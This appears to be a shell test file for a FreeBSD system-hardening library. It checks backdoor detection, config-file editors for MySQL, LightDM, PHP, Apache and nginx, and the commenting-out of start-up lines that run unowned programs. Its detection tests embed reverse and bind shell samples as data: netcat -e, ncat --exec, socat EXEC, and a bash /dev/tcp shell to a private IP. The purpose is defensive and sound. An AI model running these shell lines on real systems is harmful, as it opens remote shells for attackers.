#!/usr/bin/env bash
# freebsd/tests/test-persist.sh - offline tests of freebsd/lib/persist.sh (backdoor regexes, INI/flat-file editors).
# Usage: bash freebsd/tests/test-persist.sh
set -u
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
CP_STATE_DIR=$(mktemp -d); export CP_STATE_DIR
trap 'rm -rf "$CP_STATE_DIR"' EXIT
. "$HERE/../lib/common.sh"
. "$HERE/../lib/persist.sh"
T=$CP_STATE_DIR
PASS=0; FAIL=0
eq() { if [[ $2 == "$3" ]]; then PASS=$((PASS+1)); else FAIL=$((FAIL+1)); printf 'FAIL %s\n  expected: %q\n  actual:   %q\n' "$1" "$2" "$3"; fi; }
bd() { printf '%s\n' "$1" >"$T/x"; backdoor_lines "$T/x" >/dev/null && echo yes || echo no; }

# ---------- backdoor detection ----------
eq "bluefire rc.local line" yes "$(bd '(nc -lk 127.0.0.1 4444 >/dev/null 2>&1 &)')"
eq "bluefire cron line" yes "$(bd "*/2 * * * * root pgrep -f 'nc -lk 127.0.0.1 31337' >/dev/null || nc -lk 127.0.0.1 31337 >/dev/null 2>&1")"
eq "nc -e" yes "$(bd 'nc 10.0.0.5 9001 -e /bin/sh')"
eq "ncat listen" yes "$(bd '/usr/local/bin/ncat -l -p 8888 --exec /bin/sh')"
eq "socat" yes "$(bd 'socat TCP-LISTEN:7777,fork EXEC:/bin/sh')"
eq "dev tcp" yes "$(bd 'bash -i >& /dev/tcp/10.0.0.1/4242 0>&1')"
eq "python socket" yes "$(bd "python3 -c 'import socket,subprocess;s=socket.socket()'")"
eq "commented" no "$(bd '# nc -lk 4444')"
eq "plain profile line" no "$(bd 'BLOCKSIZE=K;	export BLOCKSIZE')"
eq "sync command" no "$(bd 'rsync -av /src /dst')"
eq "func name with nc" no "$(bd 'func -l')"
eq "echo of nc in word" no "$(bd 'sync -l')"
cat >"$T/profile" <<'EOF'
# System-wide .profile file for sh(1).
BLOCKSIZE=K;	export BLOCKSIZE
(nc -lk 127.0.0.1 5555 >/dev/null 2>&1 &) 2>/dev/null
EOF
eq "strip keeps rest" $'# System-wide .profile file for sh(1).\nBLOCKSIZE=K;\texport BLOCKSIZE' "$(strip_backdoor_stream "$T/profile")"
printf '#!/bin/sh\n(nc -lk 127.0.0.1 4444 >/dev/null 2>&1 &)\n' >"$T/rc.local"
strip_backdoor_stream "$T/rc.local" >"$T/rc2"
has_active_lines "$T/rc2"; eq "rc.local empty after strip" 1 $?
has_active_lines "$T/rc.local"; eq "rc.local active before" 0 $?

eq "kld_list_without" "linux64 /boot/modules/x.ko" "$(kld_list_without 'linux64 if_tap.ko /boot/modules/x.ko' if_tap)"
eq "kld_list_without none" "" "$(kld_list_without 'linux' linux)"
[[ "nc" =~ $LISTENER_PROG_RE ]] && r=yes || r=no; eq "listener prog nc" yes $r
[[ "python3.11" =~ $LISTENER_PROG_RE ]] && r=yes || r=no; eq "listener prog python" yes $r
[[ "sshd" =~ $LISTENER_PROG_RE ]] && r=yes || r=no; eq "listener prog sshd" no $r

# ---------- INI ----------
cat >"$T/my.cnf" <<'EOF'
[client]
port = 3306

[mysqld]
#bind-address = 127.0.0.1
local-infile = 1
port = 3306

[mysqldump]
quick
EOF
eq "ini_get" 1 "$(ini_get "$T/my.cnf" mysqld local-infile)"
eq "ini_get absent" "" "$(ini_get "$T/my.cnf" client local-infile)"
ini_kv_set_stream "$T/my.cnf" mysqld local-infile 0 " = " >"$T/m1"
eq "ini_set replace" 0 "$(ini_get "$T/m1" mysqld local-infile)"
ini_kv_set_stream "$T/m1" mysqld bind-address 127.0.0.1 " = " >"$T/m2"
eq "ini_set from comment" 127.0.0.1 "$(ini_get "$T/m2" mysqld bind-address)"
eq "ini_set comment replaced in place" "bind-address = 127.0.0.1" "$(sed -n 5p "$T/m2")"
ini_kv_set_stream "$T/m2" mysqld skip-name-resolve 1 " = " >"$T/m3"
eq "ini_set add in section" 1 "$(ini_get "$T/m3" mysqld skip-name-resolve)"
eq "ini_set add before blank" "skip-name-resolve = 1" "$(sed -n 8p "$T/m3")"
ini_kv_set_stream "$T/m3" 'Seat:*' allow-guest false >"$T/m4"
eq "ini_set new section" $'[Seat:*]\nallow-guest=false' "$(tail -2 "$T/m4")"
eq "ini other sections kept" 3306 "$(ini_get "$T/m4" client port)"
cat >"$T/lightdm.conf" <<'EOF'
[LightDM]
[Seat:*]
#greeter-hide-users=false
allow-guest=true
autologin-user=student
EOF
ini_kv_set_stream "$T/lightdm.conf" 'Seat:*' allow-guest false >"$T/l1"
ini_kv_set_stream "$T/l1" 'Seat:*' greeter-hide-users true >"$T/l2"
eq "lightdm guest" false "$(ini_get "$T/l2" 'Seat:*' allow-guest)"
eq "lightdm hide" true "$(ini_get "$T/l2" 'Seat:*' greeter-hide-users)"
eq "lightdm autologin kept" student "$(ini_get "$T/l2" 'Seat:*' autologin-user)"

# ---------- flat files ----------
cat >"$T/php.ini" <<'EOF'
[PHP]
; expose_php = On
expose_php = On
allow_url_include=On
EOF
eq "flat_get" On "$(flat_get "$T/php.ini" expose_php)"
eq "flat_get nospace" On "$(flat_get "$T/php.ini" allow_url_include)"
flat_set_stream "$T/php.ini" expose_php "expose_php = Off" >"$T/p1"
eq "flat_set active" Off "$(flat_get "$T/p1" expose_php)"
eq "flat_set keeps comment" "; expose_php = On" "$(sed -n 2p "$T/p1")"
flat_set_stream "$T/p1" display_errors "display_errors = Off" >"$T/p2"
eq "flat_set append" "display_errors = Off" "$(tail -1 "$T/p2")"
printf '#anonymous_enable=NO\nlocal_enable=YES\n' >"$T/vs"
flat_set_stream "$T/vs" anonymous_enable "anonymous_enable=NO" >"$T/v1"
eq "flat_set uses comment" $'anonymous_enable=NO\nlocal_enable=YES' "$(cat "$T/v1")"
printf 'ServerTokens Full\nServerSignature On\n' >"$T/httpd"
eq "flat_get apache" Full "$(flat_get "$T/httpd" servertokens)"
eq "flat_set apache" "ServerTokens Prod" "$(flat_set_stream "$T/httpd" ServerTokens "ServerTokens Prod" | head -1)"

# ---------- nginx ----------
cat >"$T/nginx.conf" <<'EOF'
worker_processes  1;
http {
    include       mime.types;
    server {
        listen 80;
    }
}
EOF
nginx_tokens_off "$T/nginx.conf"; eq "nginx tokens not off" 1 $?
nginx_tokens_stream "$T/nginx.conf" >"$T/n1"
nginx_tokens_off "$T/n1"; eq "nginx tokens off" 0 $?
eq "nginx line placed" "    server_tokens off;" "$(sed -n 3p "$T/n1")"
sed 's/listen 80;/listen 80; server_tokens on;/' "$T/nginx.conf" >"$T/n2"
eq "nginx inline replaced" "        listen 80; server_tokens off;" "$(nginx_tokens_stream "$T/n2" | grep server_tokens)"


# ---------- start-up file lines that run a program from no package ----------
mkdir -p "$T/lx"; : >"$T/lx/helper"; chmod 755 "$T/lx/helper"; : >"$T/lx/data"; chmod 644 "$T/lx/data"
is_pkg_file() { [[ $1 != "$T/lx/"* ]]; }
is_protected_path() { return 1; }
unflag() { :; }; backup_file() { :; }
eq "rc line runs unowned exec" "$T/lx/helper" "$(rc_unowned_exec "( $T/lx/helper >& /dev/null & )")"
eq "rc line reading a plain file is kept" "" "$(rc_unowned_exec "source $T/lx/data")"
eq "rc line with packaged program is kept" "" "$(rc_unowned_exec 'set path = (/sbin /bin /usr/sbin /usr/bin)')"
printf '%s\n' '# csh.cshrc' 'alias h history 25' "( $T/lx/helper >& /dev/null & )" 'set prompt = "%n@%m:%~ %# "' >"$T/cshrc"
rc_comment_exec "$T/cshrc"
eq "rc line commented, rest kept" "# disabled by cp scripts: ( $T/lx/helper >& /dev/null & )" "$(sed -n 3p "$T/cshrc")"
eq "rc other lines untouched" 'alias h history 25|set prompt = "%n@%m:%~ %# "' "$(sed -n '2p;4p' "$T/cshrc" | paste -sd'|' -)"

printf '\n%d passed, %d failed\n' "$PASS" "$FAIL"
(( FAIL == 0 ))
